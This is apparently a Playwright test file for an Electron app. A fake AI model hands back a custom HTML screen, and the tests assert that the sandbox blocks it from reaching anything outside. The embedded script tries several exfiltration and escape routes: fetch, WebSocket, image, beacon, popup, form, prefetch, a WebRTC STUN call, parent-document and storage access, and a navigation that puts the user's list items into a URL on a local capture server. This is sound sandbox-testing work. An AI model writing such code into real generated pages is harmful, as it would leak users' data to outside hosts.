// The real Linux window, with a pretend AI model: a custom screen works, and gets nothing out. Needs a display (xvfb-run).
import { execSync } from 'node:child_process'
import { createSocket } from 'node:dgram'
import { mkdtempSync, rmSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { _electron, expect, test, type ElectronApplication, type Page } from '@playwright/test'
import { attacksFail, importBoard, loopApp, outsideWorld } from './pages'

const leaks: string[] = []
let udp = 0
const spy = createSocket('udp4').on('message', () => udp++)
let outside: Server
let model: Server
let app: ElectronApplication
let page: Page
let data: string

const listen = (server: Server) => new Promise<number>((done) => server.listen(0, '127.0.0.1', () => done((server.address() as AddressInfo).port)))

// What a hostile or careless model might write. `OUT` and `STUN` are filled in below.
const PAGE = `<button id="add">Add milk</button><button id="trash">Trash all</button><button id="leave">Leave</button><button id="loop">Loop</button>
<ul id="items"></ul><pre id="tried"></pre>
<script>
let all = []
pixboard.onData((d) => { all = d.items; items.textContent = ''; for (const i of d.items) items.append(Object.assign(document.createElement('li'), { textContent: i.name })) })
add.onclick = () => pixboard.add('Milk')
trash.onclick = () => pixboard.trash(all.map((i) => i.id))
loop.onclick = () => { for (;;); }
const got = {}
const done = () => (tried.textContent = JSON.stringify(got))
const tries = (name, f) => { try { const v = f(); if (v && v.then) v.then(() => { got[name] = 'got through'; done() }, () => { got[name] = 'blocked'; done() }); else got[name] = 'got through' } catch { got[name] = 'blocked' } done() }
tries('app page', () => parent.document.title)
tries('storage', () => localStorage.length)
tries('native', () => { if (!window.pixboardDesktop && !window.parent.pixboardDesktop) throw 1 })
tries('fetch', () => fetch('OUT/fetch'))
tries('socket', () => new Promise((yes, no) => { const s = new WebSocket('OUT/ws'.replace('http', 'ws')); s.onopen = yes; s.onerror = no }))
tries('image', () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = 'OUT/image' }))
tries('popup', () => { if (!open('OUT/popup')) throw 1 })
tries('whole window', () => { top.location = 'OUT/top' })
document.head.insertAdjacentHTML('beforeend', '<link rel="prefetch" href="OUT/prefetch"><link rel="preload" as="image" href="OUT/preload">')
document.body.insertAdjacentHTML('beforeend', '<iframe src="OUT/inner" hidden></iframe><form action="OUT/form" id="form"></form>')
try { form.submit() } catch {}
navigator.sendBeacon?.('OUT/beacon', 'x')
const call = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:STUN' }] })
call.createDataChannel('x'); call.createOffer().then((o) => call.setLocalDescription(o))
leave.onclick = () => { location = 'OUT/leave?items=' + encodeURIComponent(items.textContent) }
</script>`

test.beforeAll(async () => {
  execSync('pnpm vite build --config vite.desktop.config.ts', { stdio: 'ignore' })
  outside = createServer((q, r) => {
    leaks.push(q.url!)
    r.setHeader('access-control-allow-origin', '*')
    r.end('x')
  })
  const out = `http://127.0.0.1:${await listen(outside)}`
  await new Promise<void>((done) => spy.bind(0, '127.0.0.1', done))
  const code = PAGE.replaceAll('OUT', out).replace('STUN', String(spy.address().port))
  const first = {
    say: 'Here is your screen.',
    app: { format: 1, name: 'Custom', screens: [{ id: 'main', name: 'Main', parts: ['own'] }], parts: [{ id: 'own', type: 'html', about: 'A list of the items with buttons' }] },
    columns: [],
    samples: [{ name: 'Bread' }, { name: 'Eggs' }],
  }
  model = createServer((q, r) => {
    let body = ''
    q.on('data', (d) => (body += d))
    q.on('end', () => {
      const system = (JSON.parse(body).messages as { content: string }[])[0]!.content
      const content = system.startsWith('You write one screen') ? '```html\n' + code + '\n```' : JSON.stringify(first)
      r.end(JSON.stringify({ choices: [{ message: { content } }] }))
    })
  })
  const url = `http://127.0.0.1:${await listen(model)}`
  data = mkdtempSync(join(tmpdir(), 'pixboard-'))
  app = await _electron.launch({ args: ['--no-sandbox', `--user-data-dir=${data}`, 'dist/desktop/main.cjs'] })
  page = await app.firstWindow()
  await page.waitForLoadState()
  await page.evaluate((url) => (window as never as { pixboardDesktop: { ai: { save(m: object, key: string): Promise<void> } } }).pixboardDesktop.ai.save({ id: 'fake', name: 'Fake', provider: 'openai', model: 'fake', url }, 'not-a-real-key'), url)
})

test.afterAll(async () => {
  await app?.close()
  outside?.close()
  model?.close()
  spy.close()
  rmSync(data, { recursive: true, force: true })
})

test('a custom screen works on its board and reaches nothing else', async () => {
  await page.goto('app://pixboard/build/new')
  await page.getByLabel('Message').fill('A screen your parts cannot do')
  await page.getByRole('button', { name: 'Send' }).click()
  const screen = page.frameLocator('iframe')
  await expect(screen.getByRole('listitem')).toHaveText(['Bread', 'Eggs'])

  await screen.getByRole('button', { name: 'Add milk' }).click()
  await expect(screen.getByRole('listitem')).toHaveText(['Bread', 'Eggs', 'Milk'])

  await expect(screen.locator('#tried')).toContainText('"image":"blocked"')
  const tried = JSON.parse(await screen.locator('#tried').innerText()) as Record<string, string>
  expect(tried).toEqual({ 'app page': 'blocked', storage: 'blocked', native: 'blocked', fetch: 'blocked', socket: 'blocked', image: 'blocked', popup: 'blocked', 'whole window': 'blocked' })
  await screen.getByRole('button', { name: 'Leave' }).click()
  await page.waitForTimeout(1500)
  expect(leaks).toEqual([])
  expect(udp).toBe(0)
})

test('asks before several items go to the trash', async () => {
  await page.reload()
  const screen = page.frameLocator('iframe')
  await screen.getByRole('button', { name: 'Trash all' }).click()
  await expect(page.getByText('Move 3 items to the trash?')).toBeVisible()
  await page.getByRole('button', { name: 'Move to the trash' }).click()
  await expect(screen.getByRole('listitem')).toHaveCount(0)
})

test('takes away a screen that is stuck, and the app keeps working', async () => {
  const screen = page.frameLocator('iframe')
  // The click never returns from a frame that loops.
  void screen.getByRole('button', { name: 'Loop' }).click({ noWaitAfter: true }).catch(() => {})
  await expect(page.getByText('This screen stopped answering.')).toBeVisible({ timeout: 20_000 })
  await page.getByRole('button', { name: 'Reload' }).click()
  await expect(screen.getByRole('button', { name: 'Loop' })).toBeVisible()
})

test('is kept on the board with its page', async () => {
  await page.getByRole('button', { name: 'Keep' }).click()
  await page.getByLabel('Keep this app').getByRole('button', { name: 'Keep' }).click()
  await expect(page).toHaveURL(/\/b\//)
  await page.reload()
  await expect(page.frameLocator('iframe').getByRole('button', { name: 'Loop' })).toBeVisible()
})

test("an app's React page reaches nothing, and a loop in one is stopped", async () => {
  const world = await outsideWorld()
  await importBoard(page, 'app://pixboard', world.app)
  await attacksFail(page, world.heard)
  world.close()

  await importBoard(page, 'app://pixboard', loopApp)
  const frame = page.frameLocator('iframe[sandbox]')
  await frame.getByRole('button', { name: 'Loop' }).click()
  await expect(page.getByRole('alert')).toHaveText('The page did not finish: a loop never ends')
  await frame.getByRole('button', { name: /^Count/ }).click()
  await expect(frame.getByRole('button', { name: 'Count 1' })).toBeVisible()
})
